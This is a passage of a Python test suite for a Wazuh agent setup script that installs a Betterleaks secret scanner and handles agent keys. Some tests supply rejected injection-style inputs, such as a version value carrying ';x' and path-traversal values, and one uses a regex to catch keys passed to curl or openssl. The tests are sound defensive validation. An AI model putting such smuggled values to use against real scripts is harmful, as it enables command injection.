        self.assertEqual(added, [r"(^|/)\.env\.prd$", r"(^|/)master\.key$", r"(^|/)app\+1\.cfg$"])
        for name, hit in (("x/.env.prd", True), (".env.prd", True), ("x/.env.prdx", False), ("master.key", True),
                          ("xmaster.key", False), ("app+1.cfg", True), ("appp1.cfg", False)):
            self.assertEqual(any(re_.search(p, name) for p in added), hit, name)
        self.assertIn(hashlib.sha256((d / "skip").read_bytes()).hexdigest() + "  skip", (d / "kiz-agent").read_text())
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_what_the_line_skips_reaches_the_agent_and_a_changed_list_is_noticed(self):
        r = self.setup_agent(KIZ_SECRETS_SKIP=".env.prd")
        self.assertEqual(r.returncode, 0, r.stderr)
        d = self.app_with_unreadable("srv/a", ".env.prd")
        done, secrets = self.run_installed()
        self.assertEqual((done["status"], secrets), ("ok", []))             # the file the setup wrote is the one read
        (d / "other.key").write_text("x")
        (d / "other.key").chmod(0)
        self.addCleanup((d / "other.key").chmod, 0o644)
        (self.root / "var/lib/kiz-agent/last").unlink()
        [s] = self.run_installed()[1]
        self.assertEqual((s["status"], s["unreadable"]), ("unreadable", 1))
        # the list changed on the server (to hide a file): the agent checks it, as Betterleaks and its settings
        with open(self.set_dir() / "skip", "a") as f:
            f.write("other.key\n")
        (self.root / "var/lib/kiz-agent/last").unlink()
        self.assertEqual(self.run_installed()[0]["status"], "bad_hash")

    def app_with_unreadable(self, path, name):
        d = self.root / path
        d.mkdir(parents=True)
        (d / "go.sum").write_text("x")
        (d / name).write_text("x")
        (d / name).chmod(0)
        self.addCleanup((d / name).chmod, 0o644)
        if os.access(d / name, os.R_OK):
            self.skipTest("running as root")
        return d

    def test_running_the_line_with_a_shorter_list_takes_the_rest_away(self):
        self.assertEqual(self.setup_agent(KIZ_SECRETS_SKIP=".env.prd,master.key").returncode, 0)
        self.assertEqual(self.setup_agent(KIZ_SECRETS_SKIP="master.key", FAKE_CURL="fail").returncode, 0)
        d = self.set_dir()
        self.assertEqual((d / "skip").read_text(), "master.key\n")
        self.assertNotIn("env\\.prd", (d / "betterleaks.toml").read_text())
        self.assertEqual(self.setup_agent(KIZ_SECRETS_SKIP="", FAKE_CURL="fail").returncode, 0)
        d = self.set_dir()
        self.assertEqual((d / "skip").read_text(), "")
        self.assertEqual((d / "betterleaks.toml").read_text(), (REPO / "config/betterleaks.toml").read_text())
        self.assertEqual(sorted(p.name for p in d.iterdir() if p.name.startswith(".")), [])

    def test_the_settings_on_the_server_and_on_kiz_server_are_made_alike(self):
        # wazuh-agent-setup.sh runs alone on the server: it has its own copy of scripts/lib/secrets-skip.sh's
        self.assertEqual(self.setup_agent(KIZ_SECRETS_SKIP=".env.prd,master.key,app+1.cfg").returncode, 0)
        made = subprocess.run(["bash", "-c", 'source scripts/lib/secrets-skip.sh; cat config/betterleaks.toml; '
                               'secrets_skip_toml ".env.prd,master.key,app+1.cfg"'], cwd=REPO, capture_output=True,
                              text=True, check=True).stdout
        self.assertEqual((self.set_dir() / "betterleaks.toml").read_text(), made)

    def test_a_skip_list_that_is_not_plain_names_changes_nothing(self):
        for bad in ("a/b", "..", ".", "*.key", "a b", "a,,b", ",", ",a", "a,", "a.key\n*", "x" * 129,
                    ",".join(f"a{i}" for i in range(101))):
            with self.subTest(bad=bad):
                r = subprocess.run(["bash", "-c", 'source "$1"; kiz_agent_inputs_ok', "-",
                                    str(REPO / "scripts" / "wazuh-agent-setup.sh")], capture_output=True, text=True,
                                   env={"PATH": os.environ["PATH"], **self.line_env(), "KIZ_SECRETS_SKIP": bad})
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("KIZ_SECRETS_SKIP", r.stderr)

    def test_a_missing_tool_is_named_with_how_to_install_it(self):
        bin2 = Path(self.tmp.name) / "bin2"
        bin2.mkdir()
        for tool in ("bash", "cat", "chmod", "mktemp", "mv", "rm", "dirname", "sha256sum", "gzip", "gunzip", "base64",
                     "grep", "mkdir", "stat", "cksum", "cut", "awk", "id", "printf", "env", "timeout", "find", "od", "tr",
                     "sort", "head", "date", "flock", "readlink", "chown"):
            if shutil.which(tool):
                (bin2 / tool).symlink_to(shutil.which(tool))
        for f in ("curl", "uname"):
            (bin2 / f).symlink_to(self.bin / f)
        r = self.setup_agent(PATH=str(bin2))
        self.assert_installed_without_betterleaks(r, "tar")
        self.assertIn("apt-get install -y tar", r.stderr)
        self.assertIn("dnf install -y tar", r.stderr)

    def test_a_write_that_fails_halfway_keeps_the_agent_that_was_there_and_says_so(self):
        self.assertEqual(self.setup_agent().returncode, 0)
        before = self.files()
        (self.root / "var/lib/kiz-agent/last").write_text("1\n")
        import base64, gzip
        # settings that end halfway: the write fails partway, as on a full disk
        toml = base64.b64encode(gzip.compress(b"[extend]\n# " + os.urandom(20000).hex().encode())[:2000]).decode()
        r = self.setup_agent(KIZ_BL_CONFIG_GZ=toml)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("kiz could not finish putting the kiz agent on this server", r.stderr)
        self.assertIn("run this line again", r.stderr)
        after = self.files()
        self.assertEqual(after, before)                                     # nothing half changed, no file left
        self.assertTrue((self.root / "var/lib/kiz-agent/last").exists())

    def test_a_write_that_fails_after_a_new_betterleaks_keeps_the_old_one_with_the_old_agent(self):
        # the old agent checks Betterleaks against its own KIZ_SUMS: a new Betterleaks with it would stop every look
        import base64, gzip, hashlib
        self.assertEqual(self.setup_agent().returncode, 0)
        before = self.files()
        new = self.make_tarball("new.tar.gz", [("betterleaks", self.program + b"# 1.9.1\n", 0o755)])
        toml = base64.b64encode(gzip.compress(b"[extend]\n# " + os.urandom(20000).hex().encode())[:2000]).decode()
        r = self.setup_agent(FAKE_TARBALL=str(new), BETTERLEAKS_VERSION="1.9.1",
                             BETTERLEAKS_SHA256_LINUX_X64=hashlib.sha256(new.read_bytes()).hexdigest(), KIZ_BL_CONFIG_GZ=toml)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("What was there is kept", r.stderr)
        after = self.files()
        self.assertEqual(after, before)
        self.assertEqual(self.run_installed()[0]["status"], "ok")
        # the same line once the disk has room: the new one is in, with an agent that takes it
        r = self.setup_agent(FAKE_TARBALL=str(new), BETTERLEAKS_VERSION="1.9.1",
                             BETTERLEAKS_SHA256_LINUX_X64=hashlib.sha256(new.read_bytes()).hexdigest())
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.set_dir() / "betterleaks").read_bytes(), self.program + b"# 1.9.1\n")
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_a_write_that_fails_after_betterleaks_could_not_be_downloaded_keeps_what_was_there(self):
        import base64, gzip
        self.assertEqual(self.setup_agent().returncode, 0)
        before = self.files()
        toml = base64.b64encode(gzip.compress(b"[extend]\n# " + os.urandom(20000).hex().encode())[:2000]).decode()
        r = self.setup_agent(FAKE_CURL="fail", BETTERLEAKS_VERSION="1.9.1", BETTERLEAKS_SHA256_LINUX_X64="c" * 64,
                             KIZ_BL_CONFIG_GZ=toml)
        self.assertNotEqual(r.returncode, 0)
        after = self.files()
        self.assertEqual(after, before)

    def test_a_betterleaks_that_lost_its_mode_is_made_runnable_again_without_github(self):
        self.assertEqual(self.setup_agent().returncode, 0)
        (self.set_dir() / "betterleaks").chmod(0o644)
        self.assertEqual(self.run_installed()[0]["status"], "no_scanner")
        r = self.setup_agent(FAKE_CURL="fail")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(len(self.curl_calls()), 1)                       # kept: not downloaded again
        self.assertEqual((self.set_dir() / "betterleaks").stat().st_mode & 0o777, 0o755)
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_a_full_disk_while_downloading_or_unpacking_keeps_the_betterleaks_there(self):
        # not "gone": the program there is still the right one, and the agent keeps looking with it
        import hashlib
        self.assertEqual(self.setup_agent().returncode, 0)
        before = self.files()
        new = self.make_tarball("new.tar.gz", [("betterleaks", self.program + b"# 1.9.1\n", 0o755)])
        pins = {"FAKE_TARBALL": str(new), "BETTERLEAKS_VERSION": "1.9.1",
                "BETTERLEAKS_SHA256_LINUX_X64": hashlib.sha256(new.read_bytes()).hexdigest()}
        full_tar = f'#!/bin/bash\n[[ "$1" == -xzf ]] && exit 2\nexec {shutil.which("tar")} "$@"\n'
        for name, env, prog in (("curl", {"FAKE_CURL": "full"}, None), ("tar", {}, full_tar)):
            with self.subTest(name=name):
                if prog:
                    (self.bin / "tar").write_text(prog)
                    (self.bin / "tar").chmod(0o755)
                r = self.setup_agent(**pins, **env)
                (self.bin / "tar").unlink(missing_ok=True)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("is the disk full?", r.stderr)
                self.assertNotIn("has no betterleaks", r.stderr)
                after = self.files()
                self.assertEqual(after, before)
                (self.root / "var/lib/kiz-agent/last").unlink(missing_ok=True)   # the subtest before ran it
                self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_a_set_that_cannot_be_put_in_place_keeps_the_one_there(self):
        # the new set is renamed into sets/ whole: a rename that fails leaves the set Wazuh runs, and nothing more
        import hashlib
        self.assertEqual(self.setup_agent().returncode, 0)
        before = self.files()
        new = self.make_tarball("new.tar.gz", [("betterleaks", self.program + b"# 1.9.1\n", 0o755)])
        (self.bin / "mv").write_text('#!/bin/bash\n[[ "${@: -1}" == */sets/* ]] && exit 1\nexec /usr/bin/mv "$@"\n')
        (self.bin / "mv").chmod(0o755)
        r = self.setup_agent(FAKE_TARBALL=str(new), BETTERLEAKS_VERSION="1.9.1",
                             BETTERLEAKS_SHA256_LINUX_X64=hashlib.sha256(new.read_bytes()).hexdigest())
        (self.bin / "mv").unlink()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("What was there is kept", r.stderr)
        self.assertIn("run this line again", r.stderr)
        self.assertEqual(self.files(), before)
        self.assertEqual(self.run_installed()[0]["status"], "ok")
        r = self.setup_agent(FAKE_TARBALL=str(new), BETTERLEAKS_VERSION="1.9.1",
                             BETTERLEAKS_SHA256_LINUX_X64=hashlib.sha256(new.read_bytes()).hexdigest())
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.set_dir() / "betterleaks").read_bytes(), self.program + b"# 1.9.1\n")
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_a_download_without_the_program_is_not_installed(self):
        import hashlib
        bad = self.make_tarball("none.tar.gz", [("README.md", b"x\n", 0o644)])
        self.assert_installed_without_betterleaks(
            self.setup_agent(FAKE_TARBALL=str(bad), BETTERLEAKS_SHA256_LINUX_X64=hashlib.sha256(bad.read_bytes()).hexdigest()),
            "has no betterleaks")

    def test_values_that_could_reach_a_url_or_a_file_are_refused(self):
        import base64, gzip
        for name, value in (("BETTERLEAKS_VERSION", "1.9.0/../x"), ("BETTERLEAKS_VERSION", "1.9.0;x"),
                            ("BETTERLEAKS_SHA256_LINUX_X64", "A" * 64), ("BETTERLEAKS_SHA256_LINUX_ARM64", "a" * 63),
                            ("KIZ_BL_CONFIG_GZ", base64.b64encode(b"not gzip").decode()),
                            ("KIZ_AGENT_GZ", base64.b64encode(gzip.compress(b"#!/bin/bash\n")).decode())):   # no KIZ_SUMS=''
            with self.subTest(name=name, value=value):
                r = subprocess.run(["bash", "-c", 'source "$1"; kiz_agent_inputs_ok', "-",
                                    str(REPO / "scripts" / "wazuh-agent-setup.sh")], capture_output=True, text=True,
                                   env={"PATH": os.environ["PATH"], **self.line_env(), name: value})
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(name, r.stderr)
        r = subprocess.run(["bash", "-c", 'source "$1"; kiz_agent_inputs_ok', "-", str(REPO / "scripts" / "wazuh-agent-setup.sh")],
                           capture_output=True, text=True, env={"PATH": os.environ["PATH"], **self.line_env()})
        self.assertEqual((r.returncode, r.stderr), (0, ""))

    def test_a_line_without_the_kiz_agent_or_the_pinned_hashes_changes_nothing(self):
        for missing in ("KIZ_AGENT_GZ", "KIZ_BL_CONFIG_GZ", "BETTERLEAKS_VERSION", "BETTERLEAKS_SHA256_LINUX_X64",
                        "BETTERLEAKS_SHA256_LINUX_ARM64"):
            with self.subTest(missing=missing):
                r = subprocess.run(["bash", "-c", 'source "$1"; kiz_agent_inputs_ok', "-",
                                    str(REPO / "scripts" / "wazuh-agent-setup.sh")], capture_output=True, text=True,
                                   env={"PATH": os.environ["PATH"], **{k: v for k, v in self.line_env().items() if k != missing}})
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(missing, r.stderr)
                self.assertIn("./kiz scan", r.stderr)
        r = subprocess.run(["bash", "-c", 'source "$1"; kiz_agent_inputs_ok', "-", str(REPO / "scripts" / "wazuh-agent-setup.sh")],
                           capture_output=True, text=True, env={"PATH": os.environ["PATH"], **self.line_env(), "KIZ_AGENT_GZ": "bm90IGd6aXA="})
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("KIZ_AGENT_GZ", r.stderr)

    def test_the_inputs_are_checked_before_anything_is_installed(self):
        script = (REPO / "scripts" / "wazuh-agent-setup.sh").read_text()
        main = script[script.index("(return 0 2>/dev/null) && return 0"):]
        self.assertLess(main.index("kiz_agent_inputs_ok"), main.index("kiz_wazuh_read_key"))

    def test_every_server_gets_it_before_the_restart_and_the_folders_are_checked_before_the_package(self):
        script = (REPO / "scripts" / "wazuh-agent-setup.sh").read_text()
        setup = script[script.index("kiz_wazuh_setup() ("):]
        check = setup.index('kiz_agent_check_folders "$r"')
        self.assertLess(check, setup.index('echo "installing wazuh-agent'))
        self.assertLess(setup.index('kiz_wazuh_key "$work/key"'), check)   # the signing key before any change
        self.assertLess(check, setup.index('kiz_wazuh_keys_write "$keyline" "$keys"'))
        install, wodle = setup.index('kiz_agent_install "$r"'), setup.index('kiz_agent_wodle "$conf"')
        self.assertLess(install, wodle)
        self.assertLess(wodle, setup.index("systemctl restart wazuh-agent"))



class WazuhAgentKeyTest(unittest.TestCase):
    """scripts/wazuh-agent-setup.sh: the agent connects with its own key from kiz server and never enrolls itself.

    The key (./kiz agent-key wazuh <name>) is pasted hidden on a target, or piped on kiz server; it is checked, written
    to client.keys for root and the agent only, and enrollment through port 1515 is turned off, before the agent
    restarts. The key is never in an argument (ps), a log or on the screen.
    """

    HEX = "0123456789abcdef" * 4
    # the package's ossec.conf, installed with WAZUH_MANAGER and WAZUH_AGENT_NAME (its <enrollment> block)
    PACKAGE = ("<ossec_config>\n  <client>\n    <server>\n      <address>10.0.0.5</address>\n      <port>1514</port>\n"
               "      <protocol>tcp</protocol>\n    </server>\n    <crypto_method>aes</crypto_method>\n"
               "    <enrollment>\n      <enabled>yes</enabled>\n      <agent_name>app01</agent_name>\n"
               "      <authorization_pass_path>etc/authd.pass</authorization_pass_path>\n    </enrollment>\n"
               "  </client>\n  <syscheck>\n    <disabled>no</disabled>\n  </syscheck>\n</ossec_config>\n")

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.d = Path(self.tmp.name)

    def fn(self, call, *args, stdin=subprocess.DEVNULL, input=None, **env_more):
        return subprocess.run(["bash", "-c", f'source "$1"; shift; {call}', "-", str(REPO / "scripts" / "wazuh-agent-setup.sh"),
                               *args], capture_output=True, text=True, env={"PATH": os.environ["PATH"], **env_more},
                              stdin=None if input is not None else stdin, input=input, timeout=30)

    def b64(self, text):
        import base64
        return base64.b64encode(text.encode()).decode()

    def test_a_key_of_this_agent_gives_its_client_keys_line(self):
        r = self.fn('kiz_wazuh_key_line "$1" "$2"', self.b64(f"003 app01 any {self.HEX}"), "app01")
        self.assertEqual((r.returncode, r.stdout), (0, f"003 app01 any {self.HEX}"), r.stderr)

    def test_what_is_not_this_agent_s_key_is_refused_without_showing_it(self):
        cases = {"3 fields": f"003 app01 {self.HEX}", "5 fields": f"003 app01 any {self.HEX} x",
                 "63 hex": f"003 app01 any {self.HEX[:-1]}", "not lower hex": f"003 app01 any {self.HEX.upper()}",
                 "another agent": f"003 app02 any {self.HEX}", "two lines": f"003 app01 any {self.HEX}\n004 app01 any {self.HEX}",
                 "no id": f"x app01 any {self.HEX}", "an address": f"003 app01 10.0.0.9 {self.HEX}",
                 "two spaces": f"003  app01 any {self.HEX}"}
        for why, text in cases.items():
            with self.subTest(why=why):
                r = self.fn('kiz_wazuh_key_line "$1" "$2"', self.b64(text), "app01")
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(r.stdout, "")
                self.assertNotIn(self.HEX[:16], r.stderr)
                self.assertIn("./kiz agent-key --copy wazuh app01", r.stderr)
        for broken in ("!!!!", "abc", "", self.b64(f"003 app01 any {self.HEX}")[:-3]):
            with self.subTest(broken=broken):
                self.assertNotEqual(self.fn('kiz_wazuh_key_line "$1" "$2"', broken, "app01").returncode, 0)

    def test_kiz_server_s_own_line_reads_the_key_from_the_pipe(self):
        r = self.fn('kiz_wazuh_read_key app01', input="S0VZ\n")
        self.assertEqual((r.returncode, r.stdout), (0, "S0VZ"), r.stderr)

    def test_an_empty_pipe_says_the_key_command_on_the_left_failed(self):
        r = self.fn('kiz_wazuh_read_key kiz-server', input="")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("the command on the left of |", r.stderr)
        self.assertIn("./kiz agent-key --print wazuh kiz-server", r.stderr)

    def test_on_a_target_the_key_is_asked_with_where_it_comes_from(self):
        tty = self.d / "tty"
        tty.write_text("S0VZ\n")
        r = self.fn('kiz_wazuh_ask_key app01', KIZ_TTY=str(tty))
        self.assertEqual((r.returncode, r.stdout), (0, "S0VZ"), r.stderr)
        self.assertIn("  ./kiz agent-key --copy wazuh app01\n", r.stderr)
        self.assertTrue(r.stderr.endswith("Wazuh key: received. Working on it: this can take a minute or two\n"), r.stderr)   # the place to paste comes last
        here = subprocess.run(["hostname"], capture_output=True, text=True).stdout.strip()
        self.assertIn(f"On your PC (not here on {here}), in the kiz folder", r.stderr)
        tty.write_text("\n")
        self.assertNotEqual(self.fn('kiz_wazuh_ask_key app01', KIZ_TTY=str(tty)).returncode, 0)

    def test_the_key_pasted_on_a_terminal_is_not_echoed(self):
        import pty
        import select
        import termios
        key = self.b64(f"003 app01 any {self.HEX}")
        pid, fd = pty.fork()
        if pid == 0:
            # stdin is the terminal: the line asks (a pipe is kiz server's own line)
            os.execvpe("bash", ["bash", "-c", f'source "$1"; kiz_wazuh_read_key app01 > "{self.d}/out"',
                                "-", str(REPO / "scripts" / "wazuh-agent-setup.sh")],
                       {"PATH": os.environ["PATH"], "KIZ_TTY": "/dev/tty"})
        seen = b""
        try:
            while b"Wazuh key: " not in seen:
                if select.select([fd], [], [], 10)[0]:
                    seen += os.read(fd, 1024)
                else:
                    self.fail(f"no prompt: {seen!r}")
            for _ in range(100):
                if not termios.tcgetattr(fd)[3] & termios.ECHO:
                    break
                time.sleep(0.05)
            else:
                self.fail("the terminal kept echoing: the key would show")
            os.write(fd, (key + "\n").encode())
            while select.select([fd], [], [], 10)[0]:
                try:
                    chunk = os.read(fd, 1024)
                except OSError:
                    break
                if not chunk:
                    break
                seen += chunk
        finally:
            done, status = os.waitpid(pid, os.WNOHANG)
            if not done:
                time.sleep(1)
                done, status = os.waitpid(pid, os.WNOHANG)
            if not done:
                os.kill(pid, signal.SIGKILL)
                _, status = os.waitpid(pid, 0)
        self.assertEqual(os.waitstatus_to_exitcode(status), 0, seen)
        self.assertNotIn(key.encode(), seen)
        self.assertEqual((self.d / "out").read_text(), key)

    def test_client_keys_is_for_root_and_the_agent_only_and_replaced_whole(self):
        keys = self.d / "client.keys"
        keys.write_text("001 app01 any " + "ff" * 32 + "\n")
        keys.chmod(0o644)
        line = f"003 app01 any {self.HEX}"
        r = self.fn('kiz_wazuh_keys_write "$1" "$2"', line, str(keys))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(keys.read_text(), line + "\n")                            # the old key is gone
        self.assertEqual(keys.stat().st_mode & 0o777, 0o640)
        self.assertEqual([x.name for x in self.d.iterdir()], ["client.keys"])

    def test_a_failure_halfway_keeps_the_old_keys_and_no_temporary_file(self):
        keys = self.d / "client.keys"
        keys.write_text("old\n")
        for pre in ("mv() { return 1; };", "chmod() { return 1; };"):
            with self.subTest(pre=pre):
                r = self.fn(pre + ' kiz_wazuh_keys_write "$1" "$2"', f"003 app01 any {self.HEX}", str(keys))
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(keys.read_text(), "old\n")
                self.assertEqual([x.name for x in self.d.iterdir()], ["client.keys"])

    def no_enrollment(self, text, times=1):
        conf = self.d / "ossec.conf"
        conf.write_text(text)
        conf.chmod(0o660)
        for _ in range(times):
            r = self.fn('kiz_wazuh_no_enrollment "$1"', str(conf))
            if r.returncode:
                return r, conf
        return r, conf

    def enrollments(self, conf):
        import xml.etree.ElementTree as ET
        root = ET.fromstring("<r>" + re.sub(r"<!--.*?-->", "", conf.read_text(), flags=re.S) + "</r>")
        return root.findall("./ossec_config/client/enrollment")

    def test_the_agent_never_enrolls_through_1515(self):
        r, conf = self.no_enrollment(self.PACKAGE)
        self.assertEqual(r.returncode, 0, r.stderr)
        [enr] = self.enrollments(conf)                                              # the package's own block
        self.assertEqual([e.text for e in enr.findall("enabled")], ["no"])
        self.assertEqual(enr.findtext("agent_name"), "app01")                       # the rest is kept
        self.assertEqual(conf.stat().st_mode & 0o777, 0o660)
        self.assertEqual([x.name for x in self.d.iterdir()], ["ossec.conf"])

    def test_running_it_again_changes_nothing(self):
        once = self.no_enrollment(self.PACKAGE)[1].read_text()
        r, conf = self.no_enrollment(once, times=3)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(conf.read_text(), once)

    def test_a_client_without_enrollment_gets_it_inside(self):
        for text in (self.PACKAGE.replace("<enabled>yes</enabled>\n      ", ""),
                     re.sub(r"    <enrollment>.*</enrollment>\n", "", self.PACKAGE, flags=re.S)):
            with self.subTest(text=text):
                r, conf = self.no_enrollment(text, times=2)
                self.assertEqual(r.returncode, 0, r.stderr)
                [enr] = self.enrollments(conf)
                self.assertEqual([e.text for e in enr.findall("enabled")], ["no"])

    def test_an_enrollment_block_inside_a_comment_is_not_the_client_s(self):
        # commented-out settings: Wazuh skips them, so the real <client> still enrolls unless kiz adds its own
        text = re.sub(r"    <enrollment>.*</enrollment>\n", "", self.PACKAGE, flags=re.S).replace(
            "<ossec_config>\n", "<ossec_config>\n  <!--\n    <enrollment>\n      <enabled>yes</enabled>\n"
            "    </enrollment>\n    </client>\n  -->\n", 1)
        r, conf = self.no_enrollment(text, times=2)
        self.assertEqual(r.returncode, 0, r.stderr)
        [enr] = self.enrollments(conf)
        self.assertEqual([e.text for e in enr.findall("enabled")], ["no"])
        self.assertIn("  <!--\n    <enrollment>\n      <enabled>yes</enabled>\n", conf.read_text())   # left as it was

    def test_settings_kiz_cannot_read_stop_and_change_nothing(self):
        for text in ("<ossec_config>\n  <syscheck/>\n</ossec_config>\n", WazuhAgentWatchKizTest.CONF,
                     self.PACKAGE.replace("    <enrollment>\n      <enabled>yes</enabled>",
                                          "    <enrollment><enabled>yes</enabled>")):
            with self.subTest(text=text):
                r, conf = self.no_enrollment(text)
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(conf.read_text(), text)
                self.assertEqual([x.name for x in self.d.iterdir()], ["ossec.conf"])

    def test_the_key_is_asked_and_checked_before_anything_is_installed(self):
        # the order on an installed agent, up to the one restart: WazuhAgentSetupRunTest
        main = main_lines(REPO / "scripts" / "wazuh-agent-setup.sh")
        read = main.index("kiz_wazuh_read_key")
        self.assertLess(main.index("kiz_on_target"), read)
        self.assertLess(read, main.index("kiz_wazuh_key_line"))
        self.assertLess(main.index("kiz_wazuh_key_line"), main.index('kiz_wazuh_setup "" "$keyline"'))
        self.assertNotIn("manage_agents -i", (REPO / "scripts" / "wazuh-agent-setup.sh").read_text())   # in ps

    def test_the_key_is_never_an_argument_of_another_program(self):
        # ps shows every program's arguments to every user: only shell builtins and functions get the key
        external = re.compile(r'\b(awk|sed|grep|python3?|perl|base64|openssl|tee|cat|manage_agents|curl|xargs|env|'
                              r'docker|echo\s.*\|)\b[^|;&]*"\$\{?(key|b64|keyline|line)\b')
        for name in ("wazuh-agent-setup.sh", "agent-key.sh"):
            for n, text in enumerate((REPO / "scripts" / name).read_text().splitlines(), 1):
                text = re.sub(r'<<<\s*"\$\{?[a-z0-9_]+\}?"', "", text)               # a here-string is stdin
                with self.subTest(file=name, line=n):
                    self.assertIsNone(external.search(text), text)


class WazuhAgentKeyFromPcTest(unittest.TestCase):
    """scripts/wazuh-agent-setup.sh run by ./kiz scan from the user's PC (KIZ_FROM_PC): what keeps it from saying it is
    ready for the key (kiz_wazuh_from_pc_ok), and the key read from the connection (kiz_wazuh_read_key)."""

    KIZ_CONF = ("<ossec_config>\n</ossec_config>\n<!-- kiz-no-remote-upgrade: begin (written by kiz) -->\n"
                "<ossec_config/>\n<!-- kiz-no-remote-upgrade: end -->\n")

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        t = Path(self.tmp.name)
        self.root, self.bin = t / "root", t / "bin"
        (self.root / "var/ossec/etc").mkdir(parents=True)
        self.bin.mkdir()
        # sudo -l -U <user> as root: $SUDO_SAYS (SUDO_FAIL: it fails)
        (self.bin / "sudo").write_text('#!/usr/bin/env bash\n[[ -n "${SUDO_FAIL:-}" ]] && exit 1\nprintf "%b" "$SUDO_SAYS"\n')
        (self.bin / "sudo").chmod(0o755)

    def ok(self, conf=KIZ_CONF, says="    env_reset, !log_input, use_pty\n", opts=None, **env):
        """<says>: sudo's settings for the user, after the line sudo -l -U starts them with"""
        user = pwd.getpwuid(os.getuid()).pw_name
        if conf is not None:
            (self.root / "var/ossec/etc/ossec.conf").write_text(conf)
        if opts is not None:
            (self.root / "var/ossec/etc/local_internal_options.conf").write_text(opts)
        e = {"PATH": f"{self.bin}:{os.environ['PATH']}", "KIZ_FROM_PC": "1",
             "KIZ_SUDO_USER": user, "WAZUH_AGENT_NAME": "app01", "KIZ_OWNER_UID": str(os.getuid()),
             "SUDO_SAYS": f"Matching Defaults entries for {user} on h:\n{says}", **env}
        return subprocess.run(["bash", "-c", 'source "$1"; kiz_wazuh_from_pc_ok "$2"', "-",
                               str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.root)],
                              capture_output=True, text=True, env=e, timeout=30, stdin=subprocess.DEVNULL)

    def test_a_server_kiz_set_up_or_one_without_the_agent_is_ready_for_the_key(self):
        for conf, opts in ((self.KIZ_CONF, None), (None, None),
                           ("<ossec_config/>\n<!-- kiz-agent: begin (x) -->\n<x/>\n<!-- kiz-agent: end -->\n", None)):
            with self.subTest(conf=conf, opts=opts):
                for f in ("ossec.conf", "local_internal_options.conf"):
                    (self.root / "var/ossec/etc" / f).unlink(missing_ok=True)
                r = self.ok(conf=conf, opts=opts)
                self.assertEqual(r.returncode, 0, r.stderr)

    def test_kiz_blocks_cut_short_or_doubled_are_no_mark_of_kizs(self):
        # kiz replaces what is between its marks: a begin without its end would take the person's settings after it
        for conf in ("<!-- kiz-agent: begin (x) -->\n<client>mine</client>\n",
                     "<!-- kiz-agent: begin (x) -->\n<!-- kiz-agent: end -->\n<!-- kiz-agent: begin (x) -->\n",
                     "<!-- kiz-agent: end -->\n<client/>\n<!-- kiz-agent: begin (x) -->\n<!-- kiz-agent: end -->\n<!-- kiz-agent: end -->\n",
                     # another of kiz's blocks inside one: replacing the outer one would take the inner one too
                     "<!-- kiz-agent: begin (x) -->\n<!-- kiz-falco: begin (x) -->\n<x/>\n<!-- kiz-falco: end -->\n"
                     "<!-- kiz-agent: end -->\n",
                     # two marks on one line: kiz reads the first only
                     "<!-- kiz-agent: begin (x) --><!-- kiz-no-remote-upgrade: begin (x) -->\n<client>mine</client>\n"
                     "<!-- kiz-agent: end -->\n",
                     # a mark and other XML on one line: kiz replaces the whole line
                     "<client>\n</client><!-- kiz-agent: begin (x) -->\n<x/>\n<!-- kiz-agent: end -->\n"):
            with self.subTest(conf=conf):
                r = self.ok(conf=conf)
                self.assertEqual(r.returncode, 1)
                self.assertIn("kiz's marks in it are cut short or doubled", r.stderr)

    def test_the_setup_itself_changes_nothing_where_a_mark_shares_its_line(self):
        # every way in (kiz server's own line, a line run by hand) goes through kiz_wazuh_setup, which rewrites the
        # blocks: it checks the marks first
        conf = "<ossec_config>\n  <client>\n  </client>\n</ossec_config><!-- kiz-agent: begin (x) -->\n<x/>\n<!-- kiz-agent: end -->\n"
        (self.root / "var/ossec/etc/ossec.conf").write_text(conf)
        r = subprocess.run(["bash", "-c", 'source "$1"; kiz_wazuh_setup "$2" "001 app01 any ' + "ab" * 32 + '"', "-",
                            str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.root)], capture_output=True,
                           text=True, timeout=30, stdin=subprocess.DEVNULL,
                           env={"PATH": f"{self.bin}:{os.environ['PATH']}", "WAZUH_VERSION": "4.14.9",
                                "WAZUH_MANAGER": "10.0.0.5", "WAZUH_AGENT_NAME": "app01"})
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("kiz's marks in it are cut short or doubled", r.stderr)
        self.assertEqual((self.root / "var/ossec/etc/ossec.conf").read_text(), conf)

    def test_an_agent_whose_settings_are_gone_is_not_taken_for_no_agent(self):
        (self.root / "var/ossec/etc/client.keys").write_text("001 app01 any " + "ab" * 32 + "\n")
        r = self.ok(conf=None)
        self.assertEqual(r.returncode, 1)
        self.assertIn("has a Wazuh agent's key but no settings", r.stderr)

    def test_an_agent_kiz_installed_before_it_wrote_its_settings_is_kizs(self):
        # the setup stopped after the package, before kiz's blocks: kiz noted the ossec.conf it left, root-only
        import hashlib
        conf = "<ossec_config>\n  <client/>\n</ossec_config>\n"
        state = self.root / "var/lib/kiz-agent"
        state.mkdir(parents=True, mode=0o700)
